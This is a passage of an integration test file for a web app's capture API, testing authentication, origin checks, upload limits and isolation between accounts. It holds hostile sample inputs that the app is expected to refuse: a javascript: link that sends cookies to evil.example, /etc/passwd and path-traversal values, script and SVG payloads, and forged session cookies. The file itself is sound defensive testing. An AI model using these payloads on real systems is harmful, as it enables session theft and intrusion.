import { AsyncLocalStorage } from "node:async_hooks";
import { randomUUID } from "node:crypto";

import { createServerClient } from "@supabase/ssr";
import { NextRequest } from "next/server";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, inject, it, vi } from "vitest";

import { cookieOptions } from "@/lib/supabase/cookie-options";

import { admin, createUserWithData, deleteUser, PNG, type TestUser } from "./helpers";

// These tests call the real route handlers, behind the real proxy, with real
// session cookies, against the local database and storage. The one stand-in is
// the cookie store: Next.js provides it inside a running server, so here it is
// a Map that plays the browser's cookie jar.
type Jar = Map<string, string>;
const jars = vi.hoisted(() => ({ current: undefined as unknown as AsyncLocalStorage<Map<string, string>> }));
jars.current = new AsyncLocalStorage<Jar>();

vi.mock("next/headers", () => ({
  cookies: async () => {
    const jar = jars.current.getStore() ?? new Map<string, string>();
    return {
      getAll: () => [...jar].map(([name, value]) => ({ name, value })),
      set: (name: string, value: string) => void (value ? jar.set(name, value) : jar.delete(name)),
    };
  },
}));

const local = inject("supabase");
process.env.NEXT_PUBLIC_SUPABASE_URL = local.url;
process.env.NEXT_PUBLIC_SUPABASE_PUBLISHABLE_KEY = local.anonKey;
// Capture must work with no service key in reach. If a capture module asked
// for one, these tests would fail here rather than quietly pass.
delete process.env.SUPABASE_SECRET_KEY;

const { proxy } = await import("@/proxy");
const { POST: captureRoute } = await import("@/app/api/capture/route");
const { POST: uploadRoute } = await import("@/app/api/capture/upload/route");
const { captureItem, reserveUpload } = await import("@/lib/capture/capture");
const { CaptureBackendError, sessionContext } = await import("@/lib/capture/context");

const HOST = "tuckaway.example";
const SITE = `https://${HOST}`;
const SENTINEL = "SENTINEL-c4e81b";
const ROUTES = { "/api/capture": captureRoute, "/api/capture/upload": uploadRoute } as const;

type User = TestUser & { jar: Jar };

// User A is the attacker in the cross-account tests. User B is the victim.
let a: User;
let b: User;
let logLines: string[];
let logSpy: ReturnType<typeof vi.spyOn>;

function clientWithJar(jar: Jar) {
  return createServerClient(local.url, local.anonKey, {
    cookieOptions,
    cookies: {
      getAll: () => [...jar].map(([name, value]) => ({ name, value })),
      setAll(cookiesToSet) {
        for (const { name, value } of cookiesToSet) {
          if (value) jar.set(name, value);
          else jar.delete(name);
        }
      },
    },
  });
}

/** Sign an existing user in with an emailed-code session, as the app does, and keep the cookies. */
async function signIn(user: TestUser): Promise<User> {
  const account = await admin.auth.admin.getUserById(user.id);
  const email = account.data.user?.email;
  if (!email) throw new Error("sign in: the test user has no email");
  const link = await admin.auth.admin.generateLink({ type: "magiclink", email });
  const code = link.data.properties?.email_otp;
  if (!code) throw new Error(`sign in: ${link.error?.message}`);
  const jar: Jar = new Map();
  const { error } = await clientWithJar(jar).auth.verifyOtp({ email, token: code, type: "email" });
  if (error || jar.size === 0) throw new Error(`sign in: ${error?.message ?? "no session cookie"}`);
  return { ...user, jar };
}

type SendOptions = { headers?: Record<string, string | null>; raw?: BodyInit; skipProxy?: boolean };

/** One request the way the app receives it: through the proxy, then the route handler. */
async function send(user: User | null, path: keyof typeof ROUTES, body: unknown, options: SendOptions = {}): Promise<Response> {
  const jar = user?.jar ?? new Map<string, string>();
  const headers = new Headers({ host: HOST, origin: SITE, "content-type": "application/json" });
  if (jar.size > 0) headers.set("cookie", [...jar].map(([name, value]) => `${name}=${value}`).join("; "));
  for (const [name, value] of Object.entries(options.headers ?? {})) {
    if (value === null) headers.delete(name);
    else headers.set(name, value);
  }
  const request = new NextRequest(`${SITE}${path}`, { method: "POST", headers, body: options.raw ?? JSON.stringify(body) });

  if (!options.skipProxy) {
    const gate = await proxy(request);
    if (gate.headers.get("x-middleware-next") !== "1") return gate;
  }
  return jars.current.run(jar, () => ROUTES[path](request));
}

const capture = (user: User | null, body: unknown, options?: SendOptions) => send(user, "/api/capture", body, options);
const reserve = (user: User | null, body: unknown, options?: SendOptions) => send(user, "/api/capture/upload", body, options);

type ItemRow = {
  id: string;
  user_id: string;
  kind: string;
  status: string;
  source_url: string | null;
  file_path: string | null;
  user_note: string | null;
  skip_ai: boolean;
};

async function itemsOf(user: TestUser): Promise<ItemRow[]> {
  const { data, error } = await admin.from("items").select("id, user_id, kind, status, source_url, file_path, user_note, skip_ai").eq("user_id", user.id).order("created_at");
  if (error) throw new Error(`items: ${error.message}`);
  return data as ItemRow[];
}

/** The items a test added: everything except the two each user starts with. */
async function added(user: TestUser): Promise<ItemRow[]> {
  return (await itemsOf(user)).filter((item) => item.id !== user.itemId && item.id !== user.imageItemId);
}

async function itemById(id: string): Promise<ItemRow | null> {
  const { data, error } = await admin.from("items").select("id, user_id, kind, status, source_url, file_path, user_note, skip_ai").eq("id", id).maybeSingle();
  if (error) throw new Error(`item: ${error.message}`);
  return data as ItemRow | null;
}

async function jobsFor(itemId: string): Promise<{ status: string; kind: string; user_id: string }[]> {
  const { data, error } = await admin.from("jobs").select("status, kind, user_id").eq("item_id", itemId);
  if (error) throw new Error(`jobs: ${error.message}`);
  return data;
}

async function capturesCounted(user: TestUser): Promise<number> {
  const { data, error } = await admin.from("usage").select("captures").eq("user_id", user.id);
  if (error) throw new Error(`usage: ${error.message}`);
  return data.reduce((sum, row) => sum + row.captures, 0);
}

async function filesOf(user: TestUser): Promise<string[]> {
  const { data, error } = await admin.storage.from("items").list(user.id, { limit: 1000 });
  if (error) throw new Error(`files: ${error.message}`);
  return data.map((file) => `${user.id}/${file.name}`).sort();
}

/** Everything a user owns, as text, to prove that nothing of theirs changed. */
async function snapshot(user: TestUser): Promise<string> {
  const tables: Record<string, unknown> = { files: await filesOf(user) };
  for (const table of ["items", "item_content", "jobs", "usage"] as const) {
    const { data, error } = await admin.from(table).select("*").eq("user_id", user.id).order(table === "usage" ? "day" : table === "item_content" ? "item_id" : "id");
    if (error) throw new Error(`snapshot ${table}: ${error.message}`);
    tables[table] = data;
  }
  return JSON.stringify(tables);
}

/** Upload straight to storage with the link from the reserve step. The app server is not involved. */
function put(url: string, bytes: Uint8Array, contentType: string): Promise<Response> {
  return fetch(url, { method: "PUT", headers: { "content-type": contentType }, body: bytes as BodyInit });
}

async function reserved(user: User, body: Record<string, unknown>): Promise<{ id: string; url: string }> {
  const response = await reserve(user, body);
  if (response.status !== 200) throw new Error(`reserve: ${response.status}`);
  const json = await response.json();
  return { id: json.id, url: json.upload.url };
}

async function cleanUp(user: TestUser | undefined) {
  if (!user) return;
  // Deleting an item removes its job with it, so no queued work is left behind.
  const stray = (await itemsOf(user)).filter((item) => item.id !== user.itemId && item.id !== user.imageItemId).map((item) => item.id);
  if (stray.length > 0) await admin.from("items").delete().in("id", stray).eq("user_id", user.id);
  const files = (await filesOf(user)).filter((path) => path !== user.filePath);
  if (files.length > 0) await admin.storage.from("items").remove(files);
}

beforeAll(async () => {
  const [alice, bob] = await Promise.all([createUserWithData("capture-alice"), createUserWithData("capture-bob")]);
  [a, b] = await Promise.all([signIn(alice), signIn(bob)]);
});

beforeEach(() => {
  logLines = [];
  logSpy = vi.spyOn(console, "log").mockImplementation((line: unknown) => void logLines.push(String(line)));
});

afterEach(async () => {
  logSpy.mockRestore();
  await Promise.all([cleanUp(a), cleanUp(b)]);
});

afterAll(async () => {
  // The seeded items still have queued jobs; deleting the users removes them.
  await Promise.all([cleanUp(a), cleanUp(b)]);
  await Promise.all([deleteUser(a), deleteUser(b)]);
});

describe("saving a link or a note", () => {
  it("saves a link as pending, with one queued job and one counted capture", async () => {
    const before = await capturesCounted(a);
    const response = await capture(a, { kind: "link", url: "https://example.com/an-article?x=1" });
    expect(response.status).toBe(201);
    const body = await response.json();
    // A session is told what was stored; the owner's setting is off here.
    expect(body).toEqual({ id: expect.stringMatching(/^[0-9a-f-]{36}$/), status: "saved", skipAi: false });

    expect(await added(a)).toEqual([
      { id: body.id, user_id: a.id, kind: "link", status: "pending", source_url: "https://example.com/an-article?x=1", file_path: null, user_note: null, skip_ai: false },
    ]);
    expect(await jobsFor(body.id)).toEqual([{ status: "queued", kind: "enrich", user_id: a.id }]);
    expect(await capturesCounted(a)).toBe(before + 1);
  });

  it("saves a note the same way", async () => {
    const before = await capturesCounted(a);
    const response = await capture(a, { kind: "note", note: "the door code is in the blue folder" });
    expect(response.status).toBe(201);
    const { id } = await response.json();

    expect(await added(a)).toEqual([
      { id, user_id: a.id, kind: "note", status: "pending", source_url: null, file_path: null, user_note: "the door code is in the blue folder", skip_ai: false },
    ]);
    expect(await jobsFor(id)).toEqual([{ status: "queued", kind: "enrich", user_id: a.id }]);
    expect(await capturesCounted(a)).toBe(before + 1);
  });

  it("keeps a note sent with a link", async () => {
    const { id } = await (await capture(a, { kind: "link", url: "https://example.com/", note: "for the trip" })).json();
    expect(await itemById(id)).toMatchObject({ kind: "link", user_note: "for the trip" });
  });

  it.each([
    ["link", { kind: "link", url: "https://example.com/private" }],
    ["note", { kind: "note", note: "do not send this anywhere" }],
  ])('saves a %s marked "don\'t analyze" as ready, with no job', async (_kind, body) => {
    const response = await capture(a, { ...body, skipAi: true });
    expect(response.status).toBe(201);
    const { id } = await response.json();
    expect(await itemById(id)).toMatchObject({ status: "ready", skip_ai: true, user_id: a.id });
    expect(await jobsFor(id)).toEqual([]);
  });

  it("saves ten items in a row, each in under a second", async () => {
    const times: number[] = [];
    for (let n = 0; n < 10; n += 1) {
      const started = performance.now();
      const response = await capture(a, n % 2 ? { kind: "note", note: `note ${n}` } : { kind: "link", url: `https://example.com/${n}` });
      times.push(performance.now() - started);
      expect(response.status).toBe(201);
    }
    expect(await added(a)).toHaveLength(10);
    expect(Math.max(...times)).toBeLessThan(1000);
  });

  it("saves the longest note when every character is written as a JSON escape", async () => {
    // 10,000 characters outside the basic plane, each as two \uXXXX escapes: 120,000 bytes.
    const raw = `{"kind":"note","note":"${"\\ud83d\\ude00".repeat(10_000)}"}`;
    expect(Buffer.byteLength(raw)).toBeGreaterThan(120_000);
    const response = await capture(a, null, { raw });
    expect(response.status).toBe(201);
    const { id } = await response.json();
    expect((await itemById(id))?.user_note).toBe("😀".repeat(10_000));
  });

  // Known and left as it is: `trim` does not count a zero-width space as
  // blank, so a note of nothing else is saved. It is the owner's own item.
  it("accepts a note that holds only a zero-width space", async () => {
    const response = await capture(a, { kind: "note", note: "\u200b" });
    expect(response.status).toBe(201);
  });

  it("accepts a link and a note exactly at the database's limits", async () => {
    // Proves the endpoint counts the way the database does: a request it
    // accepts is never then refused by a column check.
    const url = "https://example.com/" + "a".repeat(2048 - "https://example.com/".length);
    const link = await capture(a, { kind: "link", url });
    expect(link.status).toBe(201);
    const note = await capture(a, { kind: "note", note: "😀".repeat(10_000) });
    expect(note.status).toBe(201);
    expect(await added(a)).toHaveLength(2);
  });
});

describe("saving the same request twice", () => {
  it("makes one item and one job, and answers the repeat with 200", async () => {
    const id = randomUUID();
    const before = await capturesCounted(a);
    const first = await capture(a, { kind: "note", note: "once", id });
    const second = await capture(a, { kind: "note", note: "once", id });
    expect([first.status, second.status]).toEqual([201, 200]);
    expect(await second.json()).toEqual({ id, status: "saved", skipAi: false });

    expect(await added(a)).toHaveLength(1);
    expect(await jobsFor(id)).toHaveLength(1);
    expect(await capturesCounted(a)).toBe(before + 1);
  });

  it("keeps the first content when the repeat says something else", async () => {
    const id = randomUUID();
    await capture(a, { kind: "note", note: "the original", id });
    const replay = await capture(a, { kind: "link", url: "https://example.com/other", note: "changed", skipAi: true, id });
    expect(replay.status).toBe(200);
    expect(await replay.text()).not.toContain("original");

    expect(await added(a)).toEqual([
      { id, user_id: a.id, kind: "note", status: "pending", source_url: null, file_path: null, user_note: "the original", skip_ai: false },
    ]);
    expect(await jobsFor(id)).toHaveLength(1);
  });

  it("makes one item when the same request arrives twice at once", async () => {
    const id = randomUUID();
    const replies = await Promise.all([capture(a, { kind: "note", note: "tap", id }), capture(a, { kind: "note", note: "tap", id })]);
    expect(replies.map((response) => response.status).sort()).toEqual([200, 201]);
    expect(await added(a)).toHaveLength(1);
    expect(await jobsFor(id)).toHaveLength(1);
  });

  it("treats an id in capitals as the same id", async () => {
    const id = randomUUID();
    await capture(a, { kind: "note", note: "x", id });
    const again = await capture(a, { kind: "note", note: "x", id: id.toUpperCase() });
    expect(again.status).toBe(200);
    expect(await again.json()).toEqual({ id, status: "saved", skipAi: false });
  });
});

describe("saving an image", () => {
  it("reserves a link, takes the upload straight into storage, and saves an item that points at it", async () => {
    const response = await reserve(a, { contentType: "image/png", size: PNG.byteLength });
    expect(response.status).toBe(200);
    const { id, upload } = await response.json();
    const path = `${a.id}/${id}.png`;
    expect(upload).toEqual({ url: expect.any(String), method: "PUT", contentType: "image/png" });

    // The link names storage, not the app, and exactly one path in A's folder.
    const target = new URL(upload.url);
    expect(target.origin).toBe(new URL(local.url).origin);
    expect(target.pathname).toBe(`/storage/v1/object/upload/sign/items/${path}`);
    // Reserving saves nothing.
    expect(await added(a)).toEqual([]);
    expect(await filesOf(a)).toEqual([a.filePath]);

    const uploaded = await put(upload.url, PNG, "image/png");
    expect(uploaded.status).toBe(200);

    const before = await capturesCounted(a);
    const saved = await capture(a, { kind: "image", id, contentType: "image/png", note: "receipt" });
    expect(saved.status).toBe(201);
    expect(await saved.json()).toEqual({ id, status: "saved", skipAi: false });
    expect(await added(a)).toEqual([
      { id, user_id: a.id, kind: "image", status: "pending", source_url: null, file_path: path, user_note: "receipt", skip_ai: false },
    ]);
    expect(await jobsFor(id)).toEqual([{ status: "queued", kind: "enrich", user_id: a.id }]);
    expect(await capturesCounted(a)).toBe(before + 1);

    // The owner can read the file back through their own session.
    const file = await a.client.storage.from("items").download(path);
    expect(Buffer.from(await file.data!.arrayBuffer()).equals(PNG)).toBe(true);
  });

  it.each([
    ["image/jpeg", "jpg"],
    ["image/webp", "webp"],
  ])("saves %s under .%s", async (contentType, extension) => {
    const { id, url } = await reserved(a, { contentType, size: PNG.byteLength });
    expect((await put(url, PNG, contentType)).status).toBe(200);
    expect((await capture(a, { kind: "image", id, contentType })).status).toBe(201);
    expect(await itemById(id)).toMatchObject({ file_path: `${a.id}/${id}.${extension}` });
  });

  it("gives a link that works once and cannot overwrite the file", async () => {
    const { id, url } = await reserved(a, { contentType: "image/png", size: PNG.byteLength });
    expect((await put(url, PNG, "image/png")).status).toBe(200);

    const other = Buffer.concat([PNG, Buffer.from("changed")]);
    const second = await put(url, other, "image/png");
    expect(second.status).toBe(400);
    expect((await second.json()).error).toBe("Duplicate");
    // A PUT with the upsert header set by the uploader does not help either.
    const forced = await fetch(url, { method: "PUT", headers: { "content-type": "image/png", "x-upsert": "true" }, body: other as BodyInit });
    expect(forced.ok).toBe(false);

    const stored = await admin.storage.from("items").download(`${a.id}/${id}.png`);
    expect(Buffer.from(await stored.data!.arrayBuffer()).equals(PNG)).toBe(true);
    // And a new link for a path that already holds a file is refused.
    const again = await reserve(a, { contentType: "image/png", size: PNG.byteLength, id });
    expect(again.status).toBe(409);
    expect((await again.json()).error).toBe("upload_exists");
  });

  it("gives a link that cannot write to any other path or read anything", async () => {
    const { id, url } = await reserved(a, { contentType: "image/png", size: PNG.byteLength });
    const own = `${a.id}/${id}.png`;
    const elsewhere = [
      `${b.id}/${id}.png`,
      `${a.id}/${randomUUID()}.png`,
      `${a.id}/../${b.id}/${id}.png`,
      `${a.id}/..%2F${b.id}/${id}.png`,
      `${a.id}%2F..%2F${b.id}%2F${id}.png`,
      `${a.id}/${id}.png/../../${b.id}/${id}.png`,
      b.filePath,
    ];
    for (const path of elsewhere) {
      const response = await put(url.replace(own, path), PNG, "image/png");
      expect(response.ok, path).toBe(false);
    }
    expect(await filesOf(b)).toEqual([b.filePath]);
    expect(await filesOf(a)).toEqual([a.filePath]);

    // The link is for uploading only.
    expect((await fetch(url)).ok).toBe(false);
    expect((await fetch(url.replace("/object/upload/sign/", "/object/sign/"))).ok).toBe(false);
    expect((await fetch(url.replace(own, b.filePath).replace("/object/upload/sign/", "/object/sign/"))).ok).toBe(false);
  });

  it("refuses to save when nothing was uploaded", async () => {
    const { id } = await reserved(a, { contentType: "image/png", size: PNG.byteLength });
    const response = await capture(a, { kind: "image", id, contentType: "image/png" });
    expect(response.status).toBe(400);
    expect((await response.json()).error).toBe("upload_missing");
    expect(await added(a)).toEqual([]);
  });

  it("has storage refuse a file over 10 MB through the link, and then saves nothing", async () => {
    // The declared size is the client's claim. Storage counts the real bytes.
    const { id, url } = await reserved(a, { contentType: "image/png", size: 1024 });
    const tooBig = await put(url, new Uint8Array(10 * 1024 * 1024 + 1), "image/png");
    expect(tooBig.ok).toBe(false);
    expect((await tooBig.json()).statusCode).toBe("413");

    const response = await capture(a, { kind: "image", id, contentType: "image/png" });
    expect((await response.json()).error).toBe("upload_missing");
    expect(await added(a)).toEqual([]);
    expect(await filesOf(a)).toEqual([a.filePath]);
  });

  it.each(["image/gif", "image/svg+xml", "text/html", "application/pdf", "application/octet-stream"])(
    "has storage refuse a %s upload through the link, and then saves nothing",
    async (contentType) => {
      const { id, url } = await reserved(a, { contentType: "image/png", size: 100 });
      const wrong = await put(url, Buffer.from("<svg onload=alert(1)>"), contentType);
      expect(wrong.ok).toBe(false);
      expect((await wrong.json()).statusCode).toBe("415");

      const response = await capture(a, { kind: "image", id, contentType: "image/png" });
      expect((await response.json()).error).toBe("upload_missing");
      expect(await added(a)).toEqual([]);
    },
  );

  it("refuses to save a file that was stored as a different type than announced", async () => {
    // Reserved as PNG, uploaded as WebP: the name says .png, storage says WebP.
    const { id, url } = await reserved(a, { contentType: "image/png", size: PNG.byteLength });
    expect((await put(url, PNG, "image/webp")).status).toBe(200);

    const asPng = await capture(a, { kind: "image", id, contentType: "image/png" });
    expect(asPng.status).toBe(400);
    expect((await asPng.json()).error).toBe("upload_invalid");
    // Announcing WebP now looks for <id>.webp, which does not exist.
    const asWebp = await capture(a, { kind: "image", id, contentType: "image/webp" });
    expect((await asWebp.json()).error).toBe("upload_missing");
    expect(await added(a)).toEqual([]);
  });

  it("refuses the declared type and size before giving out a link", async () => {
    for (const [body, code] of [
      [{ contentType: "image/gif", size: 100 }, "unsupported_file_type"],
      [{ contentType: "image/png", size: 10 * 1024 * 1024 + 1 }, "file_too_large"],
      [{ contentType: "image/png", size: 0 }, "invalid_size"],
    ] as const) {
      const response = await reserve(a, body);
      expect(response.status).toBe(400);
      const json = await response.json();
      expect(json.error).toBe(code);
      expect(json).not.toHaveProperty("upload");
    }
  });

  // Known limit, recorded as threat 18: storage believes the declared type and
  // capture does not read the bytes. The worker's image step checks the bytes
  // before anything is sent to a model (tests/db/image.test.ts). This test pins
  // capture's behaviour so that the limit is visible, not hidden.
  it("does not look inside the file: bytes that are not an image are saved if they are labelled as one", async () => {
    const { id, url } = await reserved(a, { contentType: "image/png", size: 30 });
    expect((await put(url, Buffer.from("<html><script>alert(1)</script>"), "image/png")).status).toBe(200);
    expect((await capture(a, { kind: "image", id, contentType: "image/png" })).status).toBe(201);
    // It is stored and served as image/png, never as HTML.
    const info = await a.client.storage.from("items").info(`${a.id}/${id}.png`);
    expect(info.data?.contentType).toBe("image/png");
  });

  it('saves an image marked "don\'t analyze" as ready, with no job', async () => {
    const { id, url } = await reserved(a, { contentType: "image/png", size: PNG.byteLength });
    await put(url, PNG, "image/png");
    expect((await capture(a, { kind: "image", id, contentType: "image/png", skipAi: true })).status).toBe(201);
    expect(await itemById(id)).toMatchObject({ status: "ready", skip_ai: true });
    expect(await jobsFor(id)).toEqual([]);
  });

  it("answers a repeated confirm with 200 and makes one item", async () => {
    const { id, url } = await reserved(a, { contentType: "image/png", size: PNG.byteLength });
    await put(url, PNG, "image/png");
    const first = await capture(a, { kind: "image", id, contentType: "image/png" });
    const second = await capture(a, { kind: "image", id, contentType: "image/png" });
    expect([first.status, second.status]).toEqual([201, 200]);
    expect(await added(a)).toHaveLength(1);
    expect(await jobsFor(id)).toHaveLength(1);
  });
});

describe("bad input is refused and nothing is saved", () => {
  it.each([
    ["an ftp link", { kind: "link", url: "ftp://example.com/file" }, "unsupported_url_scheme"],
    ["a javascript link", { kind: "link", url: "javascript:fetch('//evil.example/'+document.cookie)" }, "unsupported_url_scheme"],
    ["a data link", { kind: "link", url: "data:text/html;base64,PHNjcmlwdD4=" }, "unsupported_url_scheme"],
    ["a file link", { kind: "link", url: "file:///etc/passwd" }, "unsupported_url_scheme"],
    ["a link that is not one", { kind: "link", url: "example dot com" }, "invalid_url"],
    ["an over-long link", { kind: "link", url: "https://example.com/" + "a".repeat(2029) }, "url_too_long"],
    ["a link with a password", { kind: "link", url: "https://owner:hunter2@example.com/" }, "url_has_credentials"],
    ["an over-long note", { kind: "note", note: "a".repeat(10_001) }, "note_too_long"],
    ["an over-long note on a link", { kind: "link", url: "https://example.com/", note: "😀".repeat(10_001) }, "note_too_long"],
    ["a blank note", { kind: "note", note: "   \n\t  " }, "empty_note"],
    ["a note with a NUL character", { kind: "note", note: "before\u0000after" }, "invalid_note"],
    ["an empty object", {}, "empty_request"],
    ["no kind", { note: "x" }, "invalid_kind"],
    ["a GIF", { kind: "image", id: randomUUID(), contentType: "image/gif" }, "unsupported_file_type"],
    ["an id that is a path", { kind: "note", note: "x", id: "../../etc/passwd" }, "invalid_id"],
  ])("refuses %s with its own reason", async (_name, body, code) => {
    const response = await capture(a, body);
    expect(response.status).toBe(400);
    const json = await response.json();
    expect(json.error).toBe(code);
    expect(json.message.length).toBeGreaterThan(10);
    expect(await added(a)).toEqual([]);
  });

  it("refuses an empty body", async () => {
    const response = await capture(a, null, { raw: "" });
    expect(response.status).toBe(400);
    expect((await response.json()).error).toBe("empty_request");
    expect(await added(a)).toEqual([]);
  });

  it("refuses a body over the size cap", async () => {
    const response = await capture(a, { kind: "note", note: "a".repeat(160_000) });
    expect(response.status).toBe(413);
    expect((await response.json()).error).toBe("body_too_large");
    expect(await added(a)).toEqual([]);
  });
});

describe("a signed-out request", () => {
  // Since USE-17 the proxy lets the two capture paths through, because a device
  // with a capture token has no session. The handlers are the gate; the
  // assertions in this block did not change.
  it("is turned away", async () => {
    for (const response of [await capture(null, { kind: "note", note: "x" }), await reserve(null, { contentType: "image/png", size: 1 })]) {
      expect(response.status).toBe(401);
    }
  });

  it("gets the same 401 body with the proxy in front and without it", async () => {
    const fromProxy = await capture(null, { kind: "note", note: "x" });
    const fromHandler = await capture(null, { kind: "note", note: "x" }, { skipProxy: true });
    expect([fromProxy.status, fromHandler.status]).toEqual([401, 401]);
    const body = await fromProxy.json();
    expect(body).toEqual({ error: "unauthorized", message: "Sign in first." });
    expect(await fromHandler.json()).toEqual(body);
  });

  it("is refused by the handlers themselves when the proxy is not in front", async () => {
    const before = [await snapshot(a), await snapshot(b)];
    const saved = await capture(null, { kind: "note", note: "x" }, { skipProxy: true });
    const link = await reserve(null, { contentType: "image/png", size: 1 }, { skipProxy: true });
    for (const response of [saved, link]) {
      expect(response.status).toBe(401);
      expect((await response.json()).error).toBe("unauthorized");
    }
    expect([await snapshot(a), await snapshot(b)]).toEqual(before);
  });

  it("is refused with a session cookie that was made up or changed", async () => {
    const name = [...a.jar.keys()][0];
    const forged: User = { ...a, jar: new Map([[name, "base64-" + Buffer.from(JSON.stringify({ access_token: "x.y.z", refresh_token: "r", user: { id: b.id } })).toString("base64url")]]) };
    // The real cookie with one character of the signature changed.
    const real = [...a.jar.values()].join("");
    const session = JSON.parse(Buffer.from(real.slice("base64-".length), "base64url").toString("utf8"));
    // Not the last character: its low bits are padding and decode to the same bytes.
    const at = session.access_token.length - 20;
    const swapped = session.access_token[at] === "A" ? "B" : "A";
    session.access_token = session.access_token.slice(0, at) + swapped + session.access_token.slice(at + 1);
    session.refresh_token = "not-a-refresh-token";
    const tampered: User = { ...a, jar: new Map([[name.replace(/\.\d+$/, ""), "base64-" + Buffer.from(JSON.stringify(session)).toString("base64url")]]) };

    for (const user of [forged, tampered]) {
      for (const skipProxy of [false, true]) {
        const response = await capture(user, { kind: "note", note: "x" }, { skipProxy });
        expect(response.status, `${user === forged ? "forged" : "tampered"}, proxy ${skipProxy ? "off" : "on"}`).toBe(401);
      }
    }
    expect(await added(a)).toEqual([]);
    expect(await added(b)).toEqual([]);
  });
});

describe("a request from another site", () => {
  it.each([
    ["another site's origin", { origin: "https://evil.example" }],
    ["no Origin header", { origin: null }],
    ["the null origin", { origin: "null" }],
    ["a look-alike origin", { origin: `https://${HOST}.evil.example` }],
    ["a cross-site mark from the browser", { "sec-fetch-site": "cross-site" }],
  ])("is refused with a real session cookie and %s", async (_name, headers) => {
    const saved = await capture(a, { kind: "note", note: "planted" }, { headers });
    const link = await reserve(a, { contentType: "image/png", size: 1 }, { headers });
    for (const response of [saved, link]) {
      expect(response.status).toBe(403);
      expect((await response.json()).error).toBe("forbidden_origin");
    }
    expect(await added(a)).toEqual([]);
  });

  it.each(["text/plain", "application/x-www-form-urlencoded", "multipart/form-data; boundary=x"])(
    "is refused as %s, the types a plain form can send",
    async (type) => {
      const response = await capture(a, null, { raw: JSON.stringify({ kind: "note", note: "planted" }), headers: { "content-type": type } });
      expect(response.status).toBe(415);
      expect(await added(a)).toEqual([]);
    },
  );
});

describe("cross-account", () => {
  // Without this, the "cannot" tests below would pass if capture saved nothing at all.
  it("lets each user save their own items", async () => {
    const [mine, theirs] = await Promise.all([capture(a, { kind: "note", note: "mine" }), capture(b, { kind: "note", note: "theirs" })]);
    expect([mine.status, theirs.status]).toEqual([201, 201]);
    expect((await added(a)).map((item) => item.user_note)).toEqual(["mine"]);
    expect((await added(b)).map((item) => item.user_note)).toEqual(["theirs"]);
  });

  it.each([
    ["user_id", () => ({ user_id: b.id })],
    ["userId", () => ({ userId: b.id })],
    ["owner", () => ({ owner: b.id })],
    ["status", () => ({ status: "ready" })],
    ["file_path", () => ({ file_path: b.filePath })],
    // Written only by the worker, from the fetcher's result (USE-57).
    ["final_url", () => ({ kind: "link", url: "https://example.com/saved", final_url: "https://elsewhere.example/" })],
    ["finalUrl", () => ({ kind: "link", url: "https://example.com/saved", finalUrl: "https://elsewhere.example/" })],
  ])("refuses a request that sets %s", async (_field, extra) => {
    const before = await snapshot(b);
    const response = await capture(a, { kind: "note", note: "planted", ...extra() });
    expect(response.status).toBe(400);
    expect((await response.json()).error).toBe("unknown_field");
    expect(await added(a)).toEqual([]);
    expect(await snapshot(b)).toBe(before);
  });

  it("always saves as the session's user with the database's status", async () => {
    const { id } = await (await capture(a, { kind: "note", note: "x" })).json();
    expect(await itemById(id)).toMatchObject({ user_id: a.id, status: "pending" });
  });

  it("cannot reserve an upload into another user's folder", async () => {
    const before = await snapshot(b);
    for (const body of [
      { contentType: "image/png", size: 10, id: `${b.id}/${randomUUID()}` },
      { contentType: "image/png", size: 10, id: `../${b.id}/${randomUUID()}` },
      { contentType: "image/png", size: 10, id: `..%2F${b.id}%2F${randomUUID()}` },
      { contentType: "image/png", size: 10, id: b.id + "/" },
      { contentType: "image/png", size: 10, path: b.filePath },
      { contentType: "image/png", size: 10, id: randomUUID(), folder: b.id },
      { contentType: `image/png/../../${b.id}/x`, size: 10 },
    ]) {
      const response = await reserve(a, body);
      expect(response.status).toBe(400);
      expect(await response.json()).not.toHaveProperty("upload");
    }

    // Using B's own item id only names a file in A's folder.
    const { url } = await reserved(a, { contentType: "image/png", size: PNG.byteLength, id: b.imageItemId });
    expect(new URL(url).pathname).toBe(`/storage/v1/object/upload/sign/items/${a.id}/${b.imageItemId}.png`);
    expect((await put(url, PNG, "image/png")).status).toBe(200);
    expect(await snapshot(b)).toBe(before);
  });

  it("cannot attach another user's file or confirm another user's upload", async () => {
    // B has uploaded an image and not yet saved it.
    const pending = await reserved(b, { contentType: "image/png", size: PNG.byteLength });
    expect((await put(pending.url, PNG, "image/png")).status).toBe(200);
    const before = await snapshot(b);

    // A confirms B's pending upload, and B's already-saved image.
    for (const id of [pending.id, b.imageItemId]) {
      const response = await capture(a, { kind: "image", id, contentType: "image/png" });
      expect(response.status).toBe(400);
      const text = await response.text();
      expect(JSON.parse(text).error).toBe("upload_missing");
      expect(text).not.toContain(b.id);
    }
    expect(await added(a)).toEqual([]);
    expect(await snapshot(b)).toBe(before);

    // B can still save their own upload.
    expect((await capture(b, { kind: "image", id: pending.id, contentType: "image/png" })).status).toBe(201);
    expect(await itemById(pending.id)).toMatchObject({ user_id: b.id, file_path: `${b.id}/${pending.id}.png` });
  });

  it("cannot take over, change or read another user's item by replaying its id", async () => {
    const id = randomUUID();
    expect((await capture(b, { kind: "note", note: `${SENTINEL} belongs to bob`, id })).status).toBe(201);
    const before = await snapshot(b);

    const replies = [
      await capture(a, { kind: "note", note: "overwritten", id }),
      await capture(a, { kind: "link", url: "https://evil.example/", id, skipAi: true }),
      await capture(a, { kind: "note", note: "seeded", id: b.itemId }),
    ];
    for (const response of replies) {
      expect(response.status).toBe(409);
      const text = await response.text();
      expect(JSON.parse(text)).toEqual({ error: "id_conflict", message: expect.any(String) });
      expect(text).not.toContain(SENTINEL);
      expect(text).not.toContain(b.id);
      expect(text).not.toContain(id);
    }

    // The same through the image flow: the file lands in A's folder, the item is refused.
    const { url } = await reserved(a, { contentType: "image/png", size: PNG.byteLength, id });
    await put(url, PNG, "image/png");
    expect((await capture(a, { kind: "image", id, contentType: "image/png" })).status).toBe(409);

    expect(await added(a)).toEqual([]);
    expect(await snapshot(b)).toBe(before);
    for (const line of logLines) expect(line).not.toContain(SENTINEL);
  });

  // Threat 47, not prevented: the 409 above tells A that some item has this
  // id. An id that nobody uses is saved instead. The endpoint cannot hide this,
  // because the database API gives the same answer to anyone signed in.
  it("can tell that an id is in use somewhere, as the database API already lets it", async () => {
    const unused = await capture(a, { kind: "note", note: "x", id: randomUUID() });
    const taken = await capture(a, { kind: "note", note: "x", id: b.itemId });
    expect([unused.status, taken.status]).toEqual([201, 409]);

    const direct = await a.client.from("items").insert({ id: b.itemId, kind: "note", user_note: "x" });
